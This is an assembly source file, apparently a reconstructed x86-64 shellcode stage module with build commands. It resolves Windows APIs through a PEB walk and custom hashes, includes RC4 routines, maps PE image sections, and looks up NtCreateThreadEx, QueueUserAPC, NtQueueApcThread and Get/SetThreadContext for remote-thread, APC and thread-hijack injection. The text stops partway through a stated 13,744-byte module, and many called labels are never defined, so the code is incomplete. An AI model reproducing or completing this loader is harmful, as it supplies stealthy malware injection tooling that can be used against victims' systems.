/*
 * stage_core_rtl_x64 - reconstructed position-independent x86-64 stage module
 * original record: 32_stage_core_rtl_x64.bin (13744 bytes)
 *
 * Build: clang --target=x86_64-unknown-linux-gnu -c this.S -o obj; llvm-objcopy -O binary --only-section=.text obj out.bin
 * Layout: all code is position-independent and follows the original linear layout;
 *         the final 32 bytes are a constant tail table (all 0xff / 0x00) preserved as .byte.
 * Entry:  offset 0x0
 * API resolution: no IAT/imports.  A PEB module walk (module-name hash at 0x1110)
 *         finds loaded DLLs; the export resolver at 0xf50 resolves exports by the custom
 *         32-bit hash in the helper at 0x18a0 (see inline API-hash comments).
 * Wait logic: RTL variant; no WaitForSingleObject call, returns to the caller after setup.
 * Encrypted data: none embedded as a ciphertext blob; string/fragment constants are built from
 *         immediates and annotated below.  Server-side RC4 wrapping is outside this module.
 */
.intel_syntax noprefix
.text
.globl _start

/* entry stub: stack alignment / argument shuffle, then jump to the module initializer */
.L0:
_start:
    push rcx   /* entry point (PIC) */
.L1:
    push rdx
.L2:
    push r8
.L4:
    push r9
.L6:
    mov rcx, r8
.L9:
    mov rdx, r9
.Lc:
    sub rsp, 0x10
.L10:
    call .L1900
.L15:
    add rsp, 0x10
.L19:
    pop r9
.L1b:
    pop r8
.L1d:
    pop rdx
.L1e:
    pop rcx
.L1f:
    push rax
.L20:
    push r9
.L22:
    sub rsp, 0x10
.L26:
    call .L1900
.L2b:
    add rsp, 0x10
.L2f:
    mov rcx, rax
.L32:
    pop r9
.L34:
    pop r8
.L36:
    sub rsp, 0x20
.L3a:
    call .L1ff0
.L3f:
    jmp short .L74
.L41:
    jmp short .L5e
.L43:
    jmp short .L68
.L45:
    jmp short .L74
.L47:
    jmp short .L80
.L49:
    jmp short .L8c
.L4b:
    jmp short .L68
.L4d:
    jmp short .L55
.L4f:
    jmp short .L55
.L51:
    jmp short .L55
.L53:
    jmp short .L68
.L55:
    mov r10, rcx
.L58:
    mov rax, r8
.L5b:
    jmp r9
.L5e:
    mov r10, rcx
.L61:
    mov rax, r9
.L64:
    jmp qword ptr [rsp + 0x28]
.L68:
    mov r10, rcx
.L6b:
    mov rax, qword ptr [rsp + 0x30]
.L70:
    jmp qword ptr [rsp + 0x38]
.L74:
    mov r10, rcx
.L77:
    mov rax, qword ptr [rsp + 0x38]
.L7c:
    jmp qword ptr [rsp + 0x40]
.L80:
    mov r10, rcx
.L83:
    mov rax, qword ptr [rsp + 0x50]
.L88:
    jmp qword ptr [rsp + 0x58]
.L8c:
    mov r10, rcx
.L8f:
    mov rax, qword ptr [rsp + 0x60]
.L94:
    jmp qword ptr [rsp + 0x68]
.L98:
    mov rax, qword ptr [rsp]
.L9c:
    ret
.L9d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.La0:
    sub rsp, qword ptr [rdx + 0x20]
.La4:
    mov r8, rsp
.La7:
    mov r9, qword ptr [rdx + 0x18]
.Lab:
    mov r10, qword ptr [rdx + 0x20]
.Laf:
    xor r11, r11
.Lb2:
    jmp .L1be
.Lb7:
    mov r10, qword ptr [rcx]
.Lba:
    mov rax, qword ptr [rcx + 8]
.Lbe:
    shl rax, 3
.Lc2:
    jmp .L1d4
.Lc7:
    mov rax, qword ptr [r13 + 0x10]
.Lcb:
    test rax, rax
.Lce:
    je short .Le8
.Ld0:
    cmp rax, 4
.Ld4:
    je short .L130
.Ld6:
    cmp rax, 1
.Lda:
    je short .Lfa
.Ldc:
    cmp rax, 3
.Le0:
    je short .L11e
.Le2:
    cmp rax, 2
.Le6:
    je short .L10c
.Le8:
    mov qword ptr [r13 + 0x10], rbx
.Lec:
    lea rbx, [rip]
.Lf3:
    sub rbx, -0x4f
.Lf7:
    jmp r10
.Lfa:
    mov qword ptr [r13 + 0x10], rbp
.Lfe:
    lea rbp, [rip]
.L105:
    sub rbp, -0x3d
.L109:
    jmp r10
.L10c:
    mov qword ptr [r13 + 0x10], rdi
.L110:
    lea rdi, [rip]
.L117:
    sub rdi, -0x2b
.L11b:
    jmp r10
.L11e:
    mov qword ptr [r13 + 0x10], rsi
.L122:
    lea rsi, [rip]
.L129:
    sub rsi, -0x19
.L12d:
    jmp r10
.L130:
    mov qword ptr [r13 + 0x10], r12
.L134:
    lea r12, [rip]
.L13b:
    sub r12, -7
.L13f:
    jmp r10
.L142:
    mov rcx, qword ptr [r13 + 8]
.L146:
    test rcx, rcx
.L149:
    je short .L16a
.L14b:
    cmp rcx, 2
.L14f:
    je short .L176
.L151:
    cmp rcx, 4
.L155:
    je short .L182
.L157:
    cmp rcx, 1
.L15b:
    je short .L170
.L15d:
    cmp rcx, 3
.L161:
    je short .L17c
.L163:
    mov rsp, qword ptr [r13]
.L167:
    pop r13
.L169:
    ret
.L16a:
    mov rbx, qword ptr [r13 + 0x10]
.L16e:
    jmp short .L163
.L170:
    mov rbp, qword ptr [r13 + 0x10]
.L174:
    jmp short .L163
.L176:
    mov rdi, qword ptr [r13 + 0x10]
.L17a:
    jmp short .L163
.L17c:
    mov rsi, qword ptr [r13 + 0x10]
.L180:
    jmp short .L163
.L182:
    mov r12, qword ptr [r13 + 0x10]
.L186:
    jmp short .L163
.L188:
    push r13
.L18a:
    mov r13, rdx
.L18d:
    mov qword ptr [rdx], rsp
.L190:
    sub rsp, 0x400
.L197:
    xor rax, rax
.L19a:
    push rax
.L19b:
    mov rax, qword ptr [rdx + 0x20]
.L19f:
    add rax, 0x10
.L1a3:
    and rax, 0xf
.L1a7:
    test rax, rax
.L1aa:
    je .La0
.L1b0:
    and rsp, 0xfffffffffffffff0
.L1b4:
    pop rax
.L1b5:
    xor rax, rax
.L1b8:
    push rax
.L1b9:
    jmp .La0
.L1be:
    cmp r11, r10
.L1c1:
    jge .Lb7
.L1c7:
    mov al, byte ptr [r9 + r11]
.L1cb:
    mov byte ptr [r8 + r11], al
.L1cf:
    inc r11
.L1d2:
    jmp short .L1be
.L1d4:
    mov r8, qword ptr [rcx + rax + 8]
.L1d9:
    mov qword ptr [rsp + rax], r8
.L1dd:
    sub rax, 8
.L1e1:
    jne short .L1d4
.L1e3:
    mov rdx, qword ptr [rcx + 0x18]
.L1e7:
    mov r8, qword ptr [rcx + 0x20]
.L1eb:
    mov r9, qword ptr [rcx + 0x28]
.L1ef:
    mov rcx, qword ptr [rcx + 0x10]
.L1f3:
    jmp .Lc7
.L1f8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L200:
    push rbp
.L201:
    xor eax, eax
.L203:
    mov rbp, rsp
.L206:
    push r13
.L208:
    mov r13, rdx
.L20b:
    push r12
.L20d:
    push rdi
.L20e:
    mov rdi, r9
.L211:
    push rsi
.L212:
    mov esi, r8d
.L215:
    push rbx
.L216:
    mov rbx, rcx
.L219:
    and rsp, 0xfffffffffffffff0
.L21d:
    sub rsp, 0x120
.L224:
    mov r9d, dword ptr [rbp + 0x30]
.L228:
    lea r12, [rsp + 0x20]
.L22d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L230:
    mov byte ptr [r12 + rax], al
.L234:
    add rax, 1
.L238:
    cmp rax, 0x100
.L23e:
    jne short .L230
.L240:
    mov r11, r12
.L243:
    xor r8d, r8d
.L246:
    xor r10d, r10d
.L249:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L250:
    mov eax, r10d
.L253:
    movzx ecx, byte ptr [r11]
.L257:
    add r10d, 1
.L25b:
    add r11, 1
.L25f:
    cdq
.L260:
    idiv r9d
.L263:
    movsxd rdx, edx
.L266:
    movzx eax, byte ptr [rdi + rdx]
.L26a:
    add eax, ecx
.L26c:
    add eax, r8d
.L26f:
    movzx r8d, al
.L273:
    movzx eax, al
.L276:
    add rax, r12
.L279:
    movzx edx, byte ptr [rax]
.L27c:
    mov byte ptr [r11 - 1], dl
.L280:
    mov byte ptr [rax], cl
.L282:
    cmp r10d, 0x100
.L289:
    jne short .L250
.L28b:
    mov r9d, esi
.L28e:
    mov r8, rbx
.L291:
    mov rdx, r13
.L294:
    mov rcx, r12
.L297:
    call .L2b0
.L29c:
    lea rsp, [rbp - 0x28]
.L2a0:
    pop rbx
.L2a1:
    pop rsi
.L2a2:
    pop rdi
.L2a3:
    pop r12
.L2a5:
    pop r13
.L2a7:
    pop rbp
.L2a8:
    ret
.L2a9:
    nop
.L2aa:
    nop
.L2ab:
    nop
.L2ac:
    nop
.L2ad:
    nop
.L2ae:
    nop
.L2af:
    nop
.L2b0:
    test r9d, r9d
.L2b3:
    je short .L320
.L2b5:
    push r14
.L2b7:
    xor r11d, r11d
.L2ba:
    push rdi
.L2bb:
    lea edi, [r9 - 1]
.L2bf:
    push rsi
.L2c0:
    xor esi, esi
.L2c2:
    push rbx
.L2c3:
    xor ebx, ebx
.L2c5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2c8:
    lea eax, [rsi + 1]
.L2cb:
    movzx esi, al
.L2ce:
    movzx eax, al
.L2d1:
    add rax, rcx
.L2d4:
    movzx r9d, byte ptr [rax]
.L2d8:
    lea r10d, [r9 + rbx]
.L2dc:
    movzx ebx, r10b
.L2e0:
    movzx r10d, r10b
.L2e4:
    add r10, rcx
.L2e7:
    movzx r14d, byte ptr [r10]
.L2eb:
    mov byte ptr [rax], r14b
.L2ee:
    mov byte ptr [r10], r9b
.L2f1:
    add r9b, byte ptr [rax]
.L2f4:
    movzx r9d, r9b
.L2f8:
    movzx eax, byte ptr [rcx + r9]
.L2fd:
    xor al, byte ptr [r8 + r11]
.L301:
    mov byte ptr [rdx + r11], al
.L305:
    mov rax, r11
.L308:
    add r11, 1
.L30c:
    cmp rax, rdi
.L30f:
    jne short .L2c8
.L311:
    pop rbx
.L312:
    pop rsi
.L313:
    pop rdi
.L314:
    pop r14
.L316:
    ret
.L317:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L320:
    ret
.L321:
    nop
.L322:
    nop
.L323:
    nop
.L324:
    nop
.L325:
    nop
.L326:
    nop
.L327:
    nop
.L328:
    nop
.L329:
    nop
.L32a:
    nop
.L32b:
    nop
.L32c:
    nop
.L32d:
    nop
.L32e:
    nop
.L32f:
    nop
.L330:
    push rbx
.L331:
    xor r9d, r9d
.L334:
    mov rbx, rdx
.L337:
    xor r11d, r11d
.L33a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L340:
    mov eax, r9d
.L343:
    movzx r10d, byte ptr [rcx + r9]
.L348:
    cdq
.L349:
    idiv r8d
.L34c:
    movsxd rdx, edx
.L34f:
    movzx eax, byte ptr [rbx + rdx]
.L353:
    add eax, r10d
.L356:
    add eax, r11d
.L359:
    movzx r11d, al
.L35d:
    movzx eax, al
.L360:
    add rax, rcx
.L363:
    movzx edx, byte ptr [rax]
.L366:
    mov byte ptr [rcx + r9], dl
.L36a:
    add r9, 1
.L36e:
    mov byte ptr [rax], r10b
.L371:
    cmp r9, 0x100
.L378:
    jne short .L340
.L37a:
    pop rbx
.L37b:
    ret
.L37c:
    nop
.L37d:
    nop
.L37e:
    nop
.L37f:
    nop
.L380:
    push rbp
.L381:
    mov rbp, rsp
.L384:
    push r15
.L386:
    push r14
.L388:
    push r13
.L38a:
    push r12
.L38c:
    mov r12, rcx
.L38f:
    push rdi
.L390:
    push rsi
.L391:
    mov rsi, rdx
.L394:
    mov edx, 0x140
.L399:
    push rbx
.L39a:
    and rsp, 0xfffffffffffffff0
.L39e:
    sub rsp, 0x110
.L3a5:
    mov rbx, qword ptr [rcx + 0x2f0]
.L3ac:
    xor ecx, ecx
.L3ae:
    mov qword ptr [rsp + 0x78], 0
.L3b7:
    mov qword ptr [rsp + 0x80], 0
.L3c3:
    movsxd rdi, dword ptr [rbx + 0x3c]
.L3c7:
    mov qword ptr [rsp + 0x88], 0
.L3d3:
    add rdi, rbx
.L3d6:
    mov eax, dword ptr [rdi + 0x50]
.L3d9:
    mov qword ptr [rsp + 0x90], rax
.L3e1:
    call .L1900
.L3e6:
    lea rcx, [rsp + 0x78]
.L3eb:
    lea r9, [rsp + 0x90]
.L3f3:
    mov r13, rax
.L3f6:
    mov rax, qword ptr [r12 + 0x2d8]
.L3fe:
    lea r8, [rsp + 0x88]
.L406:
    mov qword ptr [r13 + 0x18], rax
.L40a:
    mov rax, qword ptr [r12]
.L40e:
    mov qword ptr [r13 + 0x128], rax
.L415:
    mov rax, qword ptr [r12 + 8]
.L41a:
    mov qword ptr [r13 + 0x130], rax
.L421:
    mov rax, qword ptr [r12 + 0x10]
.L426:
    mov qword ptr [r13 + 0x138], rax
.L42d:
    lea rax, [rsp + 0x80]
.L435:
    mov qword ptr [rsp + 0x28], r13
.L43a:
    mov rdx, rax
.L43d:
    mov qword ptr [rsp + 0x20], r12
.L442:
    mov qword ptr [rsp + 0x68], rax
.L447:
    call .L2940
.L44c:
    mov rcx, qword ptr [rsp + 0x80]
.L454:
    mov r8d, dword ptr [rdi + 0x54]
.L458:
    mov rdx, rbx
.L45b:
    call .L2b10
.L460:
    movzx eax, word ptr [rdi + 0x14]
.L464:
    movzx ecx, word ptr [rdi + 6]
.L468:
    lea rax, [rdi + rax + 0x18]
.L46d:
    test ecx, ecx
.L46f:
    je short .L4ae
.L471:
    lea edx, [rcx - 1]
.L474:
    lea r15, [rax + 0x28]
.L478:
    lea rdx, [rdx + rdx*4]
.L47c:
    lea r14, [r15 + rdx*8]
.L480:
    jmp short .L48c
.L482:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L488:
    add r15, 0x28
.L48c:
    mov edx, dword ptr [rax + 0x14]
.L48f:
    mov r8d, dword ptr [rax + 0x10]
.L493:
    mov ecx, dword ptr [rax + 0xc]
.L496:
    add rcx, qword ptr [rsp + 0x80]
.L49e:
    add rdx, rbx
.L4a1:
    call .L2b10
.L4a6:
    mov rax, r15
.L4a9:
    cmp r15, r14
.L4ac:
    jne short .L488
.L4ae:
    mov rdx, qword ptr [rsp + 0x68]
.L4b3:
    mov rcx, rdi
.L4b6:
    call .L1760
.L4bb:
    mov rdx, qword ptr [rsp + 0x80]
.L4c3:
    mov r14d, dword ptr [rdi + 0x28]
.L4c7:
    mov rcx, qword ptr [r12 + 0x300]
.L4cf:
    lea rax, [r14 + rdx]
.L4d3:
    mov qword ptr [rsp + 0x60], rax
.L4d8:
    movsxd rax, dword ptr [rdx + 0x3c]
.L4dc:
    add rax, rdx
.L4df:
    movzx edx, word ptr [rax + 0x14]
.L4e3:
    movzx ebx, word ptr [rax + 6]
.L4e7:
    lea r10, [rax + rdx + 0x18]
.L4ec:
    mov rax, qword ptr [r12 + 0x2e0]
.L4f4:
    mov edx, 8
.L4f9:
    mov qword ptr [rsp + 0x68], r10
.L4fe:
    mov qword ptr [r13], rax
.L502:
    mov rax, qword ptr [r12 + 0x2e8]
.L50a:
    mov qword ptr [r13 + 8], rax
.L50e:
    call .L1900
.L513:
    mov edx, dword ptr [r12 + 0x218]
.L51b:
    mov r10, qword ptr [rsp + 0x68]
.L520:
    mov qword ptr [r13 + 0x10], rax
.L524:
    mov rax, qword ptr [r12 + 0x210]
.L52c:
    lea ecx, [rdx - 1]
.L52f:
    mov dword ptr [r13 + 0x80], edx
.L536:
    mov qword ptr [r13 + 0x78], rax
.L53a:
    xor eax, eax
.L53c:
    test edx, edx
.L53e:
    jle short .L55c
.L540:
    mov rdx, qword ptr [r12 + rax*8 + 0x220]
.L548:
    mov qword ptr [r13 + rax*8 + 0x88], rdx
.L550:
    mov rdx, rax
.L553:
    add rax, 1
.L557:
    cmp rcx, rdx
.L55a:
    jne short .L540
.L55c:
    mov rax, qword ptr [rsp + 0x90]
.L564:
    mov rdx, qword ptr [rsp + 0x80]
.L56c:
    mov qword ptr [r13 + 0x30], r10
.L570:
    mov dword ptr [r13 + 0x38], ebx
.L574:
    mov qword ptr [r13 + 0x28], rax
.L578:
    mov rax, qword ptr gs:[0x60]
.L581:
    mov rax, qword ptr [rax + 0xbc]
.L588:
    mov qword ptr [r13 + 0x20], rdx
.L58c:
    and eax, 0x70
.L58f:
    cmp al, 0x70
.L591:
    je .L961
.L597:
    lea eax, [rbx - 1]
.L59a:
    test ebx, ebx
.L59c:
    je .L660
.L5a2:
    lea rbx, [r10 + 0x28]
.L5a6:
    lea rax, [rax + rax*4]
.L5aa:
    lea rax, [rbx + rax*8]
.L5ae:
    lea r15, [rsp + 0xa0]
.L5b6:
    mov qword ptr [rsp + 0x68], rax
.L5bb:
    lea r14, [rsp + 0x98]
.L5c3:
    lea rdi, [rsp + 0x74]
.L5c8:
    jmp short .L608
.L5ca:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L5d0:
    mov eax, dword ptr [rsp + 0x74]
.L5d4:
    mov qword ptr [rsp + 0x28], rdi
.L5d9:
    mov r9, r15
.L5dc:
    mov r8, r14
.L5df:
    mov rcx, r12
.L5e2:
    mov dword ptr [rsp + 0x20], eax
.L5e6:
    mov rdx, 0xffffffffffffffff
.L5ed:
    call .L32a0
.L5f2:
    mov r10, rbx
.L5f5:
    cmp rbx, qword ptr [rsp + 0x68]
.L5fa:
    je short .L660
.L5fc:
    mov rdx, qword ptr [rsp + 0x80]
.L604:
    add rbx, 0x28
.L608:
    mov eax, dword ptr [r10 + 0xc]
.L60c:
    mov dword ptr [rsp + 0x74], 0
.L614:
    add rax, rdx
.L617:
    mov qword ptr [rsp + 0x98], rax
.L61f:
    mov eax, dword ptr [r10 + 8]
.L623:
    mov qword ptr [rsp + 0xa0], rax
.L62b:
    mov eax, dword ptr [r10 + 0x24]
.L62f:
    test eax, 0x40000000
.L634:
    je short .L641
.L636:
    cdq
.L637:
    and edx, 2
.L63a:
    add edx, 2
.L63d:
    mov dword ptr [rsp + 0x74], edx
.L641:
    and eax, 0x60000000
.L646:
    cmp eax, 0x60000000
.L64b:
    jne short .L5d0
.L64d:
    mov dword ptr [rsp + 0x74], 0x20
.L655:
    mov eax, 0x20
.L65a:
    jmp .L5d4
.L65f:
    nop
.L660:
    mov rax, qword ptr gs:[0x30]
.L669:
    mov rax, qword ptr [rax + 0x60]
.L66d:
    mov r8, qword ptr [r12 + 0x2f0]
.L675:
    xor edx, edx
.L677:
    mov rcx, qword ptr [rax + 0x30]
.L67b:
    call qword ptr [r12 + 0xc8]
.L683:
    movzx r9d, word ptr [r12 + 0x180]
.L68c:
    test r9w, r9w
.L690:
    jne .L988
.L696:
    xor r8d, r8d
.L699:
    xor edx, edx
.L69b:
    mov rcx, 0xffffffffffffffff
.L6a2:
    call qword ptr [r12 + 0x178]
.L6aa:
    mov rax, qword ptr [r13 + 0x48]
.L6ae:
    test rax, rax
.L6b1:
    je .L7df
.L6b7:
    cmp qword ptr [r12 + 0xb8], 0
.L6c0:
    je .L7df
.L6c6:
    mov r15, qword ptr [r13 + 0x60]
.L6ca:
    movsxd rdx, dword ptr [rax + 0x3c]
.L6ce:
    xor ecx, ecx
.L6d0:
    shr r15, 4
.L6d4:
    mov ebx, dword ptr [rax + rdx + 0x50]
.L6d8:
    mov edx, r15d
.L6db:
    shl edx, 4
.L6de:
    add ebx, 0xfff
.L6e4:
    call .L1900
.L6e9:
    and ebx, 0xfffff000
.L6ef:
    mov rdi, rax
.L6f2:
    test r15, r15
.L6f5:
    je short .L729
.L6f7:
    mov rcx, qword ptr [r13 + 0x68]
.L6fb:
    mov r8, r15
.L6fe:
    shl r8, 4
.L702:
    add r8, rax
.L705:
    sub rcx, rax
.L708:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L710:
    lea rdx, [rcx + rax]
.L714:
    mov qword ptr [rax + 8], 1
.L71c:
    add rax, 0x10
.L720:
    mov qword ptr [rax - 0x10], rdx
.L724:
    cmp rax, r8
.L727:
    jne short .L710
.L729:
    mov rax, qword ptr [r12 + 0xb8]
.L731:
    lea rdx, [rsp + 0xa0]
.L739:
    lea r8, [rsp + 0x98]
.L741:
    mov rcx, r12
.L744:
    mov dword ptr [rsp + 0x98], 0
.L74f:
    mov qword ptr [rsp + 0xa0], rax
.L757:
    mov rax, qword ptr [r13 + 0x48]
.L75b:
    mov qword ptr [rsp + 0xa8], 5
.L767:
    mov qword ptr [rsp + 0xb0], 0xffffffffffffffff
.L773:
    mov qword ptr [rsp + 0xb8], rax
.L77b:
    mov qword ptr [rsp + 0xc0], rbx
.L783:
    mov qword ptr [rsp + 0xc8], r15
.L78b:
    mov qword ptr [rsp + 0xd0], rdi
.L793:
    call .L1a70
.L798:
    mov eax, dword ptr [rsp + 0x98]
.L79f:
    test eax, eax
.L7a1:
    jne short .L7c1
.L7a3:
    mov rdx, qword ptr [r13 + 0x48]
.L7a7:
    mov r9d, r15d
.L7aa:
    mov r8, rbx
.L7ad:
    mov qword ptr [rsp + 0x20], rdi
.L7b2:
    mov rcx, 0xffffffffffffffff
.L7b9:
    call qword ptr [r12 + 0xb8]
.L7c1:
    mov rax, qword ptr gs:[0x30]
.L7ca:
    mov rax, qword ptr [rax + 0x60]
.L7ce:
    mov r8, rdi
.L7d1:
    xor edx, edx
.L7d3:
    mov rcx, qword ptr [rax + 0x30]
.L7d7:
    call qword ptr [r12 + 0xc8]
.L7df:
    mov r8, qword ptr [r12]
.L7e3:
    mov edx, 0x7d7f8ad8   /* API hash 0x7d7f8ad8 -> RtlInitializeResource */
.L7e8:
    mov rcx, r12
.L7eb:
    call .Lf50
.L7f0:
    cmp dword ptr [rsi + 0x18], 2
.L7f4:
    mov qword ptr [r13 + 0x70], rax
.L7f8:
    je .L978
.L7fe:
    mov r8, qword ptr [r12]
.L802:
    mov edx, 0xd91c3f58   /* API hash 0xd91c3f58 -> NtCreateThreadEx */
.L807:
    mov rcx, r12
.L80a:
    call .Lf50
.L80f:
    mov r8d, 1
.L815:
    xor edx, edx
.L817:
    mov qword ptr [r12 + 0x100], rax
.L81f:
    mov rcx, rax
.L822:
    call .L1800
.L827:
    mov rcx, qword ptr [r12 + 0x100]
.L82f:
    mov word ptr [r12 + 0x108], ax
.L838:
    call .L1430
.L83d:
    mov r8, qword ptr [r12]
.L841:
    mov edx, 0x5b702c37   /* API hash 0x5b702c37 -> NtAlertResumeThread; literal "7,p[" */
.L846:
    mov rcx, r12
.L849:
    mov qword ptr [r12 + 0x110], rax
.L851:
    call .Lf50
.L856:
    xor edx, edx
.L858:
    mov r8d, 1
.L85e:
    mov qword ptr [r12 + 0x130], rax
.L866:
    mov rcx, rax
.L869:
    call .L1800
.L86e:
    mov rcx, qword ptr [r12 + 0x130]
.L876:
    mov word ptr [r12 + 0x138], ax
.L87f:
    call .L1430
.L884:
    mov rdx, qword ptr [rsi + 0x24]
.L888:
    mov qword ptr [r12 + 0x140], rax
.L890:
    test rdx, rdx
.L893:
    je .La40
.L899:
    mov ecx, dword ptr [rsi + 0x20]
.L89c:
    test ecx, ecx
.L89e:
    je short .L8c1
.L8a0:
    xor eax, eax
.L8a2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L8a8:
    xor byte ptr [rdx + rax], cl
.L8ab:
    mov ecx, dword ptr [rsi + 0x20]
.L8ae:
    add rax, 1
.L8b2:
    mov rdx, qword ptr [rsi + 0x24]
.L8b6:
    cmp ecx, eax
.L8b8:
    ja short .L8a8
.L8ba:
    xor ecx, ecx
.L8bc:
    test rdx, rdx
.L8bf:
    je short .L8cc
.L8c1:
    mov rcx, r12
.L8c4:
    call .Lc80
.L8c9:
    mov rcx, rax
.L8cc:
    mov eax, dword ptr [rsi + 0x1c]
.L8cf:
    add rax, rcx
.L8d2:
    mov qword ptr [r13 + 0x70], rax
.L8d6:
    mov qword ptr [rsp + 0x58], 0
.L8df:
    xor r9d, r9d
.L8e2:
    mov rcx, r12
.L8e5:
    lea rdx, [rsp + 0xa0]
.L8ed:
    mov qword ptr [rsp + 0x50], 0x20000
.L8f6:
    mov r8d, 0x1f03ff
.L8fc:
    mov qword ptr [rsp + 0x48], 0x20000
.L905:
    mov qword ptr [rsp + 0x40], 0
.L90e:
    mov dword ptr [rsp + 0x38], 1
.L916:
    mov qword ptr [rsp + 0x30], r13
.L91b:
    mov qword ptr [rsp + 0x28], rax
.L920:
    mov qword ptr [rsp + 0x20], 0xffffffffffffffff
.L929:
    mov qword ptr [rsp + 0xa0], 0
.L935:
    call .L3070
.L93a:
    test eax, eax
.L93c:
    jne short .L961
.L93e:
    mov eax, dword ptr [rsi + 0x18]
.L941:
    test eax, eax
.L943:
    je short .L9ab
.L945:
    cmp eax, 1
.L948:
    je .La49
.L94e:
    mov rdx, qword ptr [rsp + 0xa0]
.L956:
    xor r8d, r8d
.L959:
    mov rcx, r12
.L95c:
    call .L2ed0
.L961:
    lea rsp, [rbp - 0x38]
.L965:
    pop rbx
.L966:
    pop rsi
.L967:
    pop rdi
.L968:
    pop r12
.L96a:
    pop r13
.L96c:
    pop r14
.L96e:
    pop r15
.L970:
    pop rbp
.L971:
    ret
.L972:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L978:
    mov rax, qword ptr [rsp + 0x60]
.L97d:
    mov rcx, r13
.L980:
    call rax
.L982:
    jmp short .L961
.L984:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L988:
    mov rax, qword ptr [r12 + 0x188]
.L990:
    xor r8d, r8d
.L993:
    xor edx, edx
.L995:
    mov rcx, 0xffffffffffffffff
.L99c:
    mov qword ptr [rsp + 0x20], rax
.L9a1:
    call .L41
.L9a6:
    jmp .L6aa
.L9ab:
    mov r8, qword ptr [r12 + 8]
.L9b0:
    mov rcx, r12
.L9b3:
    mov edx, 0xede63211   /* API hash 0xede63211 -> QueueUserAPC */
.L9b8:
    call .Lf50
.L9bd:
    mov r8, qword ptr [r12]
.L9c1:
    mov rcx, r12
.L9c4:
    mov edx, 0xc80d1dce   /* API hash 0xc80d1dce -> NtQueueApcThread */
.L9c9:
    mov qword ptr [r12 + 0x80], rax
.L9d1:
    call .Lf50
.L9d6:
    xor edx, edx
.L9d8:
    mov r8d, 1
.L9de:
    mov qword ptr [r12 + 0x118], rax
.L9e6:
    mov rcx, rax
.L9e9:
    call .L1800
.L9ee:
    mov rcx, qword ptr [r12 + 0x118]
.L9f6:
    mov word ptr [r12 + 0x120], ax
.L9ff:
    call .L1430
.La04:
    mov r8, qword ptr [rsp + 0x60]
.La09:
    mov r9, r13
.La0c:
    mov rcx, r12
.La0f:
    mov qword ptr [r12 + 0x128], rax
.La17:
    mov rdx, qword ptr [rsp + 0xa0]
.La1f:
    mov dword ptr [rsp + 0x28], 0
.La27:
    mov qword ptr [rsp + 0x20], 0
.La30:
    call .L3400
.La35:
    jmp .L94e
.La3a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.La40:
    mov rax, qword ptr [r13 + 0x70]
.La44:
    jmp .L8d6
.La49:
    mov r8, qword ptr [r12]
.La4d:
    mov rcx, r12
.La50:
    mov edx, 0x5056e39f   /* API hash 0x5056e39f -> NtGetContextThread */
.La55:
    call .Lf50
.La5a:
    xor edx, edx
.La5c:
    mov r8d, 1
.La62:
    mov qword ptr [r12 + 0x1c0], rax
.La6a:
    mov rcx, rax
.La6d:
    call .L1800
.La72:
    mov rcx, qword ptr [r12 + 0x1c0]
.La7a:
    mov word ptr [r12 + 0x1c8], ax
.La83:
    call .L1430
.La88:
    mov r8, qword ptr [r12]
.La8c:
    mov rcx, r12
.La8f:
    mov edx, 0xd3f495eb   /* API hash 0xd3f495eb -> NtSetContextThread */
.La94:
    mov qword ptr [r12 + 0x1d0], rax
.La9c:
    call .Lf50
.Laa1:
    xor edx, edx
.Laa3:
    mov r8d, 1
.Laa9:
    mov qword ptr [r12 + 0x1d8], rax
.Lab1:
    mov rcx, rax
.Lab4:
    call .L1800
.Lab9:
    mov rcx, qword ptr [r12 + 0x1d8]
.Lac1:
    mov word ptr [r12 + 0x1e0], ax
.Laca:
    call .L1430
.Lacf:
    mov r8, qword ptr [r12 + 8]
.Lad4:
    mov rcx, r12
.Lad7:
    mov edx, 0x5bf85008   /* API hash 0x5bf85008 -> GetThreadContext */
.Ladc:
    mov qword ptr [r12 + 0x1e8], rax
.Lae4:
    call .Lf50
.Lae9:
    mov r8, qword ptr [r12 + 8]
.Laee:
    mov rcx, r12
.Laf1:
    mov edx, 0x628ee626   /* API hash 0x628ee626 -> SetThreadContext */
.Laf6:
    mov qword ptr [r12 + 0x88], rax
.Lafe:
    call .Lf50
.Lb03:
    xor ecx, ecx
.Lb05:
    mov edx, 0x4d0
.Lb0a:
    mov qword ptr [r12 + 0x90], rax
.Lb12:
    call .L1900
.Lb17:
    mov rdx, qword ptr [rsp + 0xa0]
.Lb1f:
    mov rcx, r12
.Lb22:
    mov dword ptr [rax + 0x30], 0x10000b
.Lb29:
    mov r8, rax
.Lb2c:
    mov rbx, rax
.Lb2f:
    call .L31f0
.Lb34:
    mov rax, qword ptr [rsp + 0x60]
.Lb39:
    mov r8, rbx
.Lb3c:
    mov rcx, r12
.Lb3f:
    mov rdx, qword ptr [rsp + 0xa0]
.Lb47:
    mov qword ptr [rbx + 0x80], rax
.Lb4e:
    call .L34e0
.Lb53:
    jmp .L94e
.Lb58:
    nop
.Lb59:
    nop
.Lb5a:
    nop
.Lb5b:
    nop
.Lb5c:
    nop
.Lb5d:
    nop
.Lb5e:
    nop
.Lb5f:
    nop
.Lb60:
    push r15
.Lb62:
    push r14
.Lb64:
    push r13
.Lb66:
    push r12
.Lb68:
    push rbp
